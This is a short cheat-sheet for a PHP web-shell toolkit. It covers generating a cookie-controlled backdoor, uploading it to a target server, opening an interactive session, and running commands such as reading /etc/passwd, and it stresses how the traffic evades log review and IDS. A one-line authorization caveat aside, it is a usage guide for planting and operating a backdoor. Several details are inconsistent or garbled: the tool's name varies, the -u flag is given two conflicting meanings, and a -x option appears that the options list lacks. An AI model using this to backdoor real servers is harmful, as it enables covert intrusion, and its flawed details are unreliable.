# Introduction

+ Webaco (Web Backdoor Cookie) is a tiny Perl-based stealth terminal web shell toolkit.
+ The generated PHP backdoor reads base64-encoded commands from a cookie and returns results in a HTTP header.
+ Traffic is therefore hidden in mundane HTTP headers, invisible to most web log reviews and basic IDS.
+ Provides a fully interactive writing-like terminal session over HTTP with a TTY feel.

# Commands

1. **Generate the backdoor PHP file:**
```bash
$ webacoo -g -o cmd.php
```
+ Default backdoor password is `Blatmundy`; use `-c` to set your own.

2. **Upload the generated cmd.php to the target web server.**

3. **Set up a TCP tunnel (optional, for a full interactive session):**
```bash
$ webacoo -t -u http://target.com/cmd.php
```
+ Connects to the backdoor and spawns a terminal over HTTP cookie traffic.

4. **Run a command in the connected session:**
```bash
webacoo: > id
webacoo: > cat /etc/passwd
```

5. **Generate a module-connected backdoor with a custom user-agent:**
```bash
$ webacoo -g -o cmd.php -c MyPass -u "Mozilla/5.0 (agent)"
```

## Options

+ `-g` generate mode; requires `-o` output filename.
+ `-t` terminal mode; must be given `-u` with the backdoor URL.
+ `-c` sets the cookie/password key for the session.
+ `-u` also used as User-Agent string in generate mode.
+ `-r` enable raw output mode to skip HTTP header wrapping.

## Notes

+ Authorization: deploying Webaco backdoors is offensive — only use it on systems you are permitted to test.
+ Kali install: `apt install webacoo`.
+ Arch: `paru -S webacoo` or build from source at ` github.com/b374k/pas`.
+ The default password is public knowledge — ALWAYS set your own with `-c`.
+ Sessions die if the web server restarts; re-upload and reconnect to re-establish.
+ Use `-x` if you need to route through a proxy for your attacker-side connection.
